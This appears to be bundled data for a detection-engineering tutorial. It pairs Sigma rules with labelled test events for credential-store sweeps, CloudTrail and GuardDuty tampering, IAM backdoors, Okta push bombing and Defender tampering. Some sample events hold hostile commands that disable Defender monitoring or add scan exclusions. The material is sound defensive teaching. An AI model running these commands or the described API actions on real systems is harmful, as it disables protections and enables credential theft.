  {"_expect": true, "_note": "An attacker replicates secrets with an account they named to look like the sync account", "EventID": 4662, "SubjectUserName": "MSOL_backup", "SubjectDomainName": "CONTOSO", "ObjectType": "%{19195a5b-6da0-11d0-afd3-00c04fd930c9}", "AccessMask": "0x100", "Properties": "%%7688 {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2} {19195a5b-6da0-11d0-afd3-00c04fd930c9}"}
]
`}],"deeper/secrets-sweeps":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`AWS credentials file read`,rule:`title: AWS credentials file read
logsource:
  product: linux
  service: auditd
detection:
  selection:
    type: SYSCALL
    key: cred_aws
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`loki`,`athena`],events:`[
  {"_expect": false, "_note": "aws cli", "type": "SYSCALL", "key": "cred_aws", "exe": "/usr/local/aws-cli/v2/2.22.0/dist/aws", "auid": "1000", "node": "dev01.contoso.com"},
  {"_expect": false, "_note": "terraform provider", "type": "SYSCALL", "key": "cred_aws", "exe": "/home/alice/infra/.terraform/providers/registry.terraform.io/hashicorp/aws/5.80.0/linux_amd64/terraform-provider-aws_v5.80.0_x5", "auid": "1000", "node": "dev01.contoso.com"},
  {"_expect": true, "_note": "agent cat", "type": "SYSCALL", "key": "cred_aws", "exe": "/usr/bin/cat", "auid": "1000", "node": "dev01.contoso.com"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`count-distinct-stores`,text:`Count distinct stores`},title:`Credential store read`,rule:`title: Credential store read
id: 6f1c2a4e-8b3d-4c7a-9e2f-1d5b7c9a3e60
name: credential_store_read
logsource:
  product: linux
  service: auditd
detection:
  selection:
    type: SYSCALL
    key|startswith: 'cred_'
  condition: selection
level: informational
---
title: Secrets sweep by one identity
correlation:
  type: value_count
  rules:
    - credential_store_read
  group-by:
    - node
    - auid
  timespan: 10m
  condition:
    field: key
    gte: 3
level: high
`,pipelines:[],filters:[`title: Owning tools read their own store
logsource:
  product: linux
  service: auditd
filter:
  rules:
    - 6f1c2a4e-8b3d-4c7a-9e2f-1d5b7c9a3e60 # Credential store read
  owner_aws:
    key: cred_aws
    exe|startswith: '/usr/local/aws-cli/'
  owner_kube:
    key: cred_kube
    exe: '/usr/bin/kubectl'
  owner_docker:
    key: cred_docker
    exe: '/usr/bin/docker'
  owner_git:
    key: cred_git
    exe: '/usr/lib/git-core/git-credential-store'
  owner_ssh:
    key: cred_ssh
    exe: '/usr/bin/ssh'
  condition: not 1 of owner_*
`],targets:[`splunk`,`esql`,`loki`],events:`[
  {"_expect": false, "_note": "aws cli, own store", "type": "SYSCALL", "key": "cred_aws", "exe": "/usr/local/aws-cli/v2/2.22.0/dist/aws", "auid": "1000", "node": "dev01.contoso.com"},
  {"_expect": false, "_note": "kubectl, own store", "type": "SYSCALL", "key": "cred_kube", "exe": "/usr/bin/kubectl", "auid": "1000", "node": "dev01.contoso.com"},
  {"_expect": false, "_note": "git helper, own store", "type": "SYSCALL", "key": "cred_git", "exe": "/usr/lib/git-core/git-credential-store", "auid": "1000", "node": "dev01.contoso.com"},
  {"_expect": true, "_note": "agent cat", "type": "SYSCALL", "key": "cred_aws", "exe": "/usr/bin/cat", "auid": "1000", "node": "dev01.contoso.com"},
  {"_expect": true, "_note": "agent python", "type": "SYSCALL", "key": "cred_kube", "exe": "/usr/bin/python3", "auid": "1000", "node": "dev01.contoso.com"},
  {"_expect": true, "_note": "kubectl copied to /tmp", "type": "SYSCALL", "key": "cred_kube", "exe": "/tmp/kubectl", "auid": "1000", "node": "dev01.contoso.com"},
  {"_expect": true, "_note": "kubectl reading ssh keys", "type": "SYSCALL", "key": "cred_ssh", "exe": "/usr/bin/kubectl", "auid": "1000", "node": "dev01.contoso.com"},
  {"_expect": false, "_note": "PATH record, no key", "type": "PATH", "name": "/home/alice/.aws/credentials", "node": "dev01.contoso.com"}
]
`,replay:`[
  {"note": "One account reads three stores in four seconds", "alert": true, "every": "2s", "events": [
    {"type": "SYSCALL", "key": "cred_aws", "exe": "/usr/bin/cat", "auid": "1000", "node": "dev01.contoso.com"},
    {"type": "SYSCALL", "key": "cred_kube", "exe": "/usr/bin/python3", "auid": "1000", "node": "dev01.contoso.com"},
    {"type": "SYSCALL", "key": "cred_ssh", "exe": "/usr/bin/cat", "auid": "1000", "node": "dev01.contoso.com"}
  ]},
  {"note": "A developer uses aws, kubectl and git, each reading its own store", "alert": false, "every": "20s", "events": [
    {"type": "SYSCALL", "key": "cred_aws", "exe": "/usr/local/aws-cli/v2/2.22.0/dist/aws", "auid": "1000", "node": "dev01.contoso.com"},
    {"type": "SYSCALL", "key": "cred_kube", "exe": "/usr/bin/kubectl", "auid": "1000", "node": "dev01.contoso.com"},
    {"type": "SYSCALL", "key": "cred_git", "exe": "/usr/lib/git-core/git-credential-store", "auid": "1000", "node": "dev01.contoso.com"}
  ]},
  {"note": "A backup script reads the AWS store thirty times", "alert": false, "every": "10s", "events": [
    {"_times": 30, "type": "SYSCALL", "key": "cred_aws", "exe": "/usr/bin/tar", "auid": "1000", "node": "dev01.contoso.com"}
  ]}
]
`}],"deeper/cloudtrail-stopped":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`matching-the-api-names`,text:`Matching the API names`},title:`CloudTrail trail stopped or deleted`,rule:`title: CloudTrail trail stopped or deleted
logsource:
  product: aws
  service: cloudtrail
detection:
  selection:
    eventSource: cloudtrail.amazonaws.com
    eventName:
      - StopLogging
      - UpdateTrail
      - DeleteTrail
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker stops the organization's main trail", "eventSource": "cloudtrail.amazonaws.com", "eventName": "StopLogging", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}, "requestParameters": {"name": "main-trail"}, "sourceIPAddress": "203.0.113.45"},
  {"_expect": true, "_note": "An attacker deletes a regional trail", "eventSource": "cloudtrail.amazonaws.com", "eventName": "DeleteTrail", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}, "requestParameters": {"name": "eu-trail"}, "sourceIPAddress": "203.0.113.45"},
  {"_expect": true, "_note": "An attacker keeps the trail running but drops every management event", "eventSource": "cloudtrail.amazonaws.com", "eventName": "PutEventSelectors", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}, "requestParameters": {"trailName": "main-trail", "eventSelectors": [{"readWriteType": "ReadOnly", "includeManagementEvents": false}]}, "sourceIPAddress": "203.0.113.45"},
  {"_expect": false, "_note": "A dashboard reads the trail's status", "eventSource": "cloudtrail.amazonaws.com", "eventName": "GetTrailStatus", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/ExampleAudit/dashboard"}, "requestParameters": {"name": "main-trail"}, "sourceIPAddress": "192.0.2.10"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`CloudTrail or GuardDuty switched off or narrowed`,rule:`title: CloudTrail or GuardDuty switched off or narrowed
id: 4b1f6a2e-8c3d-4e57-9a10-6d2c7e3f9b41
logsource:
  product: aws
  service: cloudtrail
detection:
  selection_trail:
    eventSource: cloudtrail.amazonaws.com
    eventName:
      - StopLogging
      - UpdateTrail
      - DeleteTrail
      - PutEventSelectors
      - PutInsightSelectors
  selection_guardduty_delete:
    eventSource: guardduty.amazonaws.com
    eventName:
      - DeleteDetector
      - CreateIPSet
      - UpdateIPSet
  selection_guardduty_disable:
    eventSource: guardduty.amazonaws.com
    eventName: UpdateDetector
    requestParameters.enable: false
  selection_guardduty_archive:
    eventSource: guardduty.amazonaws.com
    eventName: CreateFilter
    requestParameters.action: ARCHIVE
  selection_guardduty_leave:
    eventSource: guardduty.amazonaws.com
    eventName:
      - DisassociateFromAdministratorAccount
      - DisassociateFromMasterAccount
  selection_log_bucket:
    eventSource: s3.amazonaws.com
    eventName: PutBucketLifecycle
    requestParameters.bucketName: example-org-cloudtrail-logs
  filter_failed:
    errorCode|exists: true
  condition: 1 of selection_* and not filter_failed
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker stops the organization's main trail", "eventSource": "cloudtrail.amazonaws.com", "eventName": "StopLogging", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}, "requestParameters": {"name": "main-trail"}, "sourceIPAddress": "203.0.113.45"},
  {"_expect": true, "_note": "An attacker keeps the trail running but drops every management event", "eventSource": "cloudtrail.amazonaws.com", "eventName": "PutEventSelectors", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}, "requestParameters": {"trailName": "main-trail", "eventSelectors": [{"readWriteType": "ReadOnly", "includeManagementEvents": false}]}, "sourceIPAddress": "203.0.113.45"},
  {"_expect": true, "_note": "An attacker suspends the GuardDuty detector", "eventSource": "guardduty.amazonaws.com", "eventName": "UpdateDetector", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}, "requestParameters": {"detectorId": "12abc34d567e8fa901bc2d34e56789f0", "enable": false}, "sourceIPAddress": "203.0.113.45"},
  {"_expect": true, "_note": "An attacker adds their own range as a trusted GuardDuty IP set", "eventSource": "guardduty.amazonaws.com", "eventName": "CreateIPSet", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}, "requestParameters": {"name": "corp-scanners", "format": "TXT", "activate": true}, "sourceIPAddress": "203.0.113.45"},
  {"_expect": true, "_note": "An attacker auto-archives every GuardDuty finding", "eventSource": "guardduty.amazonaws.com", "eventName": "CreateFilter", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}, "requestParameters": {"detectorId": "12abc34d567e8fa901bc2d34e56789f0", "name": "noise", "action": "ARCHIVE"}, "sourceIPAddress": "203.0.113.45"},
  {"_expect": true, "_note": "An attacker expires the trail's log bucket after one day", "eventSource": "s3.amazonaws.com", "eventName": "PutBucketLifecycle", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/ci-deploy"}, "requestParameters": {"bucketName": "example-org-cloudtrail-logs"}, "sourceIPAddress": "203.0.113.45"},
  {"_expect": false, "_note": "An administrator changes the GuardDuty finding frequency", "eventSource": "guardduty.amazonaws.com", "eventName": "UpdateDetector", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/ExampleSecurityAdmin/carol"}, "requestParameters": {"detectorId": "12abc34d567e8fa901bc2d34e56789f0", "findingPublishingFrequency": "FIFTEEN_MINUTES"}, "sourceIPAddress": "192.0.2.10"},
  {"_expect": false, "_note": "A low-privilege key tries to stop the trail and is denied", "eventSource": "cloudtrail.amazonaws.com", "eventName": "StopLogging", "errorCode": "AccessDenied", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/reporting"}, "requestParameters": {"name": "main-trail"}, "sourceIPAddress": "198.51.100.9"},
  {"_expect": false, "_note": "A key without the right scope tries to delete the trail and fails", "eventSource": "cloudtrail.amazonaws.com", "eventName": "DeleteTrail", "errorCode": "TrailNotFoundException", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/reporting"}, "requestParameters": {"name": "main-trail"}, "sourceIPAddress": "198.51.100.9"},
  {"_expect": false, "_note": "A dashboard reads the trail's status", "eventSource": "cloudtrail.amazonaws.com", "eventName": "GetTrailStatus", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/ExampleAudit/dashboard"}, "requestParameters": {"name": "main-trail"}, "sourceIPAddress": "192.0.2.10"}
]
`}],"deeper/iam-persistence":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`comparing-two-fields`,text:`Comparing two fields`},title:`Access key created for another user`,rule:`title: Access key created for another user
logsource:
  product: aws
  service: cloudtrail
detection:
  selection:
    eventSource: iam.amazonaws.com
    eventName: CreateAccessKey
  filter_self:
    requestParameters.userName|fieldref: userIdentity.userName
  condition: selection and not filter_self
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A stolen key belonging to bob creates a second key for alice", "eventSource": "iam.amazonaws.com", "eventName": "CreateAccessKey", "userIdentity": {"type": "IAMUser", "userName": "bob", "arn": "arn:aws:iam::111122223333:user/bob"}, "requestParameters": {"userName": "alice"}, "responseElements": {"accessKey": {"userName": "alice", "accessKeyId": "AKIAIOSFODNN7EXAMPLE", "status": "Active"}}, "sourceIPAddress": "203.0.113.45"},
  {"_expect": false, "_note": "Alice names herself when she creates a key", "eventSource": "iam.amazonaws.com", "eventName": "CreateAccessKey", "userIdentity": {"type": "IAMUser", "userName": "alice", "arn": "arn:aws:iam::111122223333:user/alice"}, "requestParameters": {"userName": "alice"}, "responseElements": {"accessKey": {"userName": "alice", "accessKeyId": "AKIAI44QH8DHBEXAMPLE", "status": "Active"}}, "sourceIPAddress": "192.0.2.10"},
  {"_expect": false, "_note": "Alice runs aws iam create-access-key with no user name", "eventSource": "iam.amazonaws.com", "eventName": "CreateAccessKey", "userIdentity": {"type": "IAMUser", "userName": "alice", "arn": "arn:aws:iam::111122223333:user/alice"}, "requestParameters": null, "responseElements": {"accessKey": {"userName": "alice", "accessKeyId": "AKIAJ7EXAMPLEKEY2", "status": "Active"}}, "sourceIPAddress": "192.0.2.10"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`IAM user backdoored by another identity`,rule:`title: IAM user backdoored by another identity
id: 7e2c5d1a-3b4f-4a69-8d0e-5f1a2b3c4d71
logsource:
  product: aws
  service: cloudtrail
detection:
  selection_key:
    eventSource: iam.amazonaws.com
    eventName: CreateAccessKey
  filter_key_self:
    responseElements.accessKey.userName|fieldref: userIdentity.userName
  selection_password:
    eventSource: iam.amazonaws.com
    eventName:
      - CreateLoginProfile
      - UpdateLoginProfile
  filter_password_self:
    requestParameters.userName|fieldref: userIdentity.userName
  selection_admin:
    eventSource: iam.amazonaws.com
    eventName: AttachUserPolicy
    requestParameters.policyArn: 'arn:aws:iam::aws:policy/AdministratorAccess'
  condition: (selection_key and not filter_key_self) or (selection_password and not filter_password_self) or selection_admin
level: high
`,pipelines:[],filters:[],targets:[`esql`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A stolen key belonging to bob creates a second key for alice", "eventSource": "iam.amazonaws.com", "eventName": "CreateAccessKey", "userIdentity": {"type": "IAMUser", "userName": "bob", "arn": "arn:aws:iam::111122223333:user/bob"}, "requestParameters": {"userName": "alice"}, "responseElements": {"accessKey": {"userName": "alice", "accessKeyId": "AKIAIOSFODNN7EXAMPLE", "status": "Active"}}, "sourceIPAddress": "203.0.113.45"},
  {"_expect": false, "_note": "Alice runs aws iam create-access-key with no user name", "eventSource": "iam.amazonaws.com", "eventName": "CreateAccessKey", "userIdentity": {"type": "IAMUser", "userName": "alice", "arn": "arn:aws:iam::111122223333:user/alice"}, "requestParameters": null, "responseElements": {"accessKey": {"userName": "alice", "accessKeyId": "AKIAJ7EXAMPLEKEY2", "status": "Active"}}, "sourceIPAddress": "192.0.2.10"},
  {"_expect": true, "_note": "Bob gives the build user a console password it never had", "eventSource": "iam.amazonaws.com", "eventName": "CreateLoginProfile", "userIdentity": {"type": "IAMUser", "userName": "bob", "arn": "arn:aws:iam::111122223333:user/bob"}, "requestParameters": {"userName": "build-svc", "passwordResetRequired": false}, "sourceIPAddress": "203.0.113.45"},
  {"_expect": false, "_note": "Alice, an IAM administrator, resets her own console password through the admin API", "eventSource": "iam.amazonaws.com", "eventName": "UpdateLoginProfile", "userIdentity": {"type": "IAMUser", "userName": "alice", "arn": "arn:aws:iam::111122223333:user/alice"}, "requestParameters": {"userName": "alice"}, "sourceIPAddress": "192.0.2.10"},
  {"_expect": true, "_note": "Bob makes a new user an administrator", "eventSource": "iam.amazonaws.com", "eventName": "AttachUserPolicy", "userIdentity": {"type": "IAMUser", "userName": "bob", "arn": "arn:aws:iam::111122223333:user/bob"}, "requestParameters": {"userName": "support-backup", "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess"}, "sourceIPAddress": "203.0.113.45"},
  {"_expect": false, "_note": "The onboarding role gives a new analyst read-only access", "eventSource": "iam.amazonaws.com", "eventName": "AttachUserPolicy", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/ExampleOnboarding/new-dave", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/ExampleOnboarding"}}}, "requestParameters": {"userName": "dave", "policyArn": "arn:aws:iam::aws:policy/ReadOnlyAccess"}, "sourceIPAddress": "192.0.2.20"},
  {"_expect": true, "_note": "The onboarding role creates a key for dave and still matches before the filter file", "eventSource": "iam.amazonaws.com", "eventName": "CreateAccessKey", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/ExampleOnboarding/new-dave", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/ExampleOnboarding"}}}, "requestParameters": {"userName": "dave"}, "responseElements": {"accessKey": {"userName": "dave", "accessKeyId": "AKIAJ8EXAMPLEKEY3", "status": "Active"}}, "sourceIPAddress": "192.0.2.20"}
]
`}],"deeper/mfa-fatigue":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`counting-denials`,text:`Counting denials`},title:`Okta Verify push rejected`,rule:`title: Okta Verify push rejected
name: okta_push_rejected
logsource:
  product: okta
  service: okta
detection:
  selection:
    eventType: user.authentication.auth_via_mfa
    debugContext.debugData.factor: OKTA_VERIFY_PUSH
    outcome.result: FAILURE
  condition: selection
level: low
---
title: Repeated Okta Verify push rejections
correlation:
  type: event_count
  rules:
    - okta_push_rejected
  group-by:
    - actor.alternateId
  timespan: 10m
  condition:
    gte: 5
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`loki@loki_okta_system_log`,`athena`],events:`[
  {"_expect": true, "_note": "Alice rejects a push she did not start", "eventType": "user.authentication.auth_via_mfa", "actor": {"alternateId": "alice@example.com"}, "debugContext": {"debugData": {"factor": "OKTA_VERIFY_PUSH"}}, "outcome": {"result": "FAILURE"}, "client": {"ipAddress": "203.0.113.45"}},
  {"_expect": true, "_note": "The attacker's sign-in sends Alice a push", "eventType": "system.push.send_factor_verify_push", "actor": {"alternateId": "alice@example.com"}, "outcome": {"result": "SUCCESS"}, "client": {"ipAddress": "203.0.113.45"}},
  {"_expect": true, "_note": "Another push arrives while Alice is asleep", "eventType": "system.push.send_factor_verify_push", "actor": {"alternateId": "alice@example.com"}, "outcome": {"result": "SUCCESS"}, "client": {"ipAddress": "203.0.113.45"}},
  {"_expect": false, "_note": "Alice approves a push from her own laptop", "eventType": "user.authentication.auth_via_mfa", "actor": {"alternateId": "alice@example.com"}, "debugContext": {"debugData": {"factor": "OKTA_VERIFY_PUSH"}}, "outcome": {"result": "SUCCESS"}, "client": {"ipAddress": "192.0.2.10"}}
]
`,replay:`[
  {"note": "Six pushes reach Alice in five minutes and she ignores each one", "alert": true, "every": "1m", "events": [
    {"_times": 6, "eventType": "system.push.send_factor_verify_push", "actor": {"alternateId": "alice@example.com"}, "outcome": {"result": "SUCCESS"}}
  ]},
  {"note": "Six pushes reach six people in five minutes", "alert": false, "every": "1m", "events": [
    {"_times": 6, "eventType": "system.push.send_factor_verify_push", "actor": {"alternateId": "user{n}@example.com"}, "outcome": {"result": "SUCCESS"}}
  ]}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`counting-pushes-sent`,text:`Counting pushes sent`},title:`Okta Verify push sent`,rule:`title: Okta Verify push sent
name: okta_push_sent
id: 2d6b8f4a-1c7e-4b3d-9e52-a8f0c1d2e391
logsource:
  product: okta
  service: okta
detection:
  selection:
    eventType: system.push.send_factor_verify_push
  condition: selection
level: low
---
title: Okta Verify push bombing
correlation:
  type: event_count
  rules:
    - okta_push_sent
  group-by:
    - actor.alternateId
  timespan: 10m
  condition:
    gte: 5
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`loki@loki_okta_system_log`,`athena`],events:`[
  {"_expect": false, "_note": "Alice rejects a push that was already counted when it was sent", "eventType": "user.authentication.auth_via_mfa", "actor": {"alternateId": "alice@example.com"}, "debugContext": {"debugData": {"factor": "OKTA_VERIFY_PUSH"}}, "outcome": {"result": "FAILURE"}, "client": {"ipAddress": "203.0.113.45"}},
  {"_expect": true, "_note": "The attacker's sign-in sends Alice a push", "eventType": "system.push.send_factor_verify_push", "actor": {"alternateId": "alice@example.com"}, "outcome": {"result": "SUCCESS"}, "client": {"ipAddress": "203.0.113.45"}},
  {"_expect": true, "_note": "Another push arrives while Alice is asleep", "eventType": "system.push.send_factor_verify_push", "actor": {"alternateId": "alice@example.com"}, "outcome": {"result": "SUCCESS"}, "client": {"ipAddress": "203.0.113.45"}},
  {"_expect": false, "_note": "Alice approves a push from her own laptop", "eventType": "user.authentication.auth_via_mfa", "actor": {"alternateId": "alice@example.com"}, "debugContext": {"debugData": {"factor": "OKTA_VERIFY_PUSH"}}, "outcome": {"result": "SUCCESS"}, "client": {"ipAddress": "192.0.2.10"}},
  {"_expect": false, "_note": "Bob signs in with a security key and gets no push", "eventType": "user.authentication.auth_via_mfa", "actor": {"alternateId": "bob@example.com"}, "debugContext": {"debugData": {"factor": "FIDO_WEBAUTHN"}}, "outcome": {"result": "SUCCESS"}, "client": {"ipAddress": "192.0.2.11"}}
]
`,replay:`[
  {"note": "Six pushes reach Alice in five minutes and she ignores each one", "alert": true, "every": "1m", "events": [
    {"_times": 6, "eventType": "system.push.send_factor_verify_push", "actor": {"alternateId": "alice@example.com"}, "outcome": {"result": "SUCCESS"}}
  ]},
  {"note": "Six pushes reach six people in five minutes", "alert": false, "every": "1m", "events": [
    {"_times": 6, "eventType": "system.push.send_factor_verify_push", "actor": {"alternateId": "user{n}@example.com"}, "outcome": {"result": "SUCCESS"}}
  ]},
  {"note": "Bob retries a mistyped password three times", "alert": false, "every": "40s", "events": [
    {"_times": 3, "eventType": "system.push.send_factor_verify_push", "actor": {"alternateId": "bob@example.com"}, "outcome": {"result": "SUCCESS"}}
  ]}
]
`},{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`takeover-after-a-help-desk-reset`,text:`Takeover after a help desk reset`},title:`Okta factors reset`,rule:`title: Okta factors reset
name: okta_factors_reset
logsource:
  product: okta
  service: okta
detection:
  selection:
    eventType: user.mfa.factor.reset_all
    outcome.result: SUCCESS
  condition: selection
level: low
---
title: Okta admin role granted or identity provider added
name: okta_admin_change
logsource:
  product: okta
  service: okta
detection:
  selection:
    eventType:
      - user.account.privilege.grant
      - system.idp.lifecycle.create
    outcome.result: SUCCESS
  condition: selection
level: medium
---
title: Okta admin change by an account whose factors were reset
correlation:
  type: temporal_ordered
  rules:
    - okta_factors_reset
    - okta_admin_change
  group-by:
    - actor.alternateId
  timespan: 1d
level: critical
`,pipelines:[],filters:[],targets:[`splunk`],events:`[
  {"_expect": true, "_note": "The help desk resets Carol's factors after a phone call", "eventType": "user.mfa.factor.reset_all", "actor": {"alternateId": "helpdesk@example.com", "type": "User"}, "target": [{"alternateId": "carol@example.com", "type": "User"}], "outcome": {"result": "SUCCESS"}},
  {"_expect": true, "_note": "Carol's account makes another user a super administrator", "eventType": "user.account.privilege.grant", "actor": {"alternateId": "carol@example.com", "type": "User"}, "target": [{"alternateId": "svc-backup@example.com", "type": "User"}], "debugContext": {"debugData": {"privilegeGranted": "Super administrator"}}, "outcome": {"result": "SUCCESS"}},
  {"_expect": false, "_note": "An admin's role grant is refused", "eventType": "user.account.privilege.grant", "actor": {"alternateId": "dave@example.com", "type": "User"}, "target": [{"alternateId": "erin@example.com", "type": "User"}], "outcome": {"result": "FAILURE"}}
]
`,replay:`[
  {"note": "Carol's factors are reset, then her account creates a super administrator", "alert": true, "every": "20m", "events": [
    {"eventType": "user.mfa.factor.reset_all", "actor": {"alternateId": "helpdesk@example.com"}, "target": [{"alternateId": "carol@example.com", "type": "User"}], "outcome": {"result": "SUCCESS"}},
    {"eventType": "user.account.privilege.grant", "actor": {"alternateId": "carol@example.com"}, "target": [{"alternateId": "svc-backup@example.com", "type": "User"}], "outcome": {"result": "SUCCESS"}}
  ]},
  {"note": "Bob's factors are reset, and Dave adds an administrator the same morning", "alert": false, "every": "20m", "events": [
    {"eventType": "user.mfa.factor.reset_all", "actor": {"alternateId": "helpdesk@example.com"}, "target": [{"alternateId": "bob@example.com", "type": "User"}], "outcome": {"result": "SUCCESS"}},
    {"eventType": "user.account.privilege.grant", "actor": {"alternateId": "dave@example.com"}, "target": [{"alternateId": "erin@example.com", "type": "User"}], "outcome": {"result": "SUCCESS"}}
  ]}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`joining-target-to-actor`,text:`Joining target to actor`},title:`Okta factors reset`,rule:`title: Okta factors reset
name: okta_factors_reset
id: 7c1e5a92-3d48-4f6b-8a07-b2f94e6d1c35
logsource:
  product: okta
  service: okta
detection:
  selection:
    eventType: user.mfa.factor.reset_all
    outcome.result: SUCCESS
  condition: selection
level: low
---
title: Okta admin role granted or identity provider added
name: okta_admin_change
logsource:
  product: okta
  service: okta
detection:
  selection:
    eventType:
      - user.account.privilege.grant
      - system.idp.lifecycle.create
    outcome.result: SUCCESS
  condition: selection
level: medium
---
title: Okta admin change by an account whose factors were reset
correlation:
  type: temporal_ordered
  rules:
    - okta_factors_reset
    - okta_admin_change
  aliases:
    account:
      okta_factors_reset: target.alternateId
      okta_admin_change: actor.alternateId
  group-by:
    - account
  timespan: 1d
level: critical
`,pipelines:[],filters:[],targets:[`splunk`],events:`[
  {"_expect": true, "_note": "The help desk resets Carol's factors after a phone call", "eventType": "user.mfa.factor.reset_all", "actor": {"alternateId": "helpdesk@example.com", "type": "User"}, "target": [{"alternateId": "carol@example.com", "type": "User"}], "outcome": {"result": "SUCCESS"}},
  {"_expect": true, "_note": "Carol's account makes another user a super administrator", "eventType": "user.account.privilege.grant", "actor": {"alternateId": "carol@example.com", "type": "User"}, "target": [{"alternateId": "svc-backup@example.com", "type": "User"}], "debugContext": {"debugData": {"privilegeGranted": "Super administrator"}}, "outcome": {"result": "SUCCESS"}},
  {"_expect": false, "_note": "An admin's role grant is refused", "eventType": "user.account.privilege.grant", "actor": {"alternateId": "dave@example.com", "type": "User"}, "target": [{"alternateId": "erin@example.com", "type": "User"}], "outcome": {"result": "FAILURE"}}
]
`,replay:`[
  {"note": "Carol's factors are reset, then her account creates a super administrator", "alert": true, "every": "20m", "events": [
    {"eventType": "user.mfa.factor.reset_all", "actor": {"alternateId": "helpdesk@example.com"}, "target": [{"alternateId": "carol@example.com", "type": "User"}], "outcome": {"result": "SUCCESS"}},
    {"eventType": "user.account.privilege.grant", "actor": {"alternateId": "carol@example.com"}, "target": [{"alternateId": "svc-backup@example.com", "type": "User"}], "outcome": {"result": "SUCCESS"}}
  ]},
  {"note": "Bob's factors are reset, and Dave adds an administrator the same morning", "alert": false, "every": "20m", "events": [
    {"eventType": "user.mfa.factor.reset_all", "actor": {"alternateId": "helpdesk@example.com"}, "target": [{"alternateId": "bob@example.com", "type": "User"}], "outcome": {"result": "SUCCESS"}},
    {"eventType": "user.account.privilege.grant", "actor": {"alternateId": "dave@example.com"}, "target": [{"alternateId": "erin@example.com", "type": "User"}], "outcome": {"result": "SUCCESS"}}
  ]}
]
`}],"deeper/defender-tampering":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`matching-the-cmdlet-by-name`,text:`Matching the cmdlet by name`},title:`Defender real-time monitoring disabled`,rule:`title: Defender real-time monitoring disabled
logsource:
  product: windows
  category: process_creation
detection:
  selection_cmdlet:
    CommandLine|contains: 'Set-MpPreference'
  selection_switch:
    CommandLine|contains: '-DisableRealtimeMonitoring'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker turns off real-time monitoring with the full parameter name", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell.exe -c Set-MpPreference -DisableRealtimeMonitoring $true"},
  {"_expect": true, "_note": "An attacker turns off real-time monitoring with the drtm alias", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell.exe -c Set-MpPreference -drtm 1"},
  {"_expect": true, "_note": "An attacker excludes the public folder before dropping a payload there", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell.exe -c Add-MpPreference -ExclusionPath C:\\\\Users\\\\Public"},
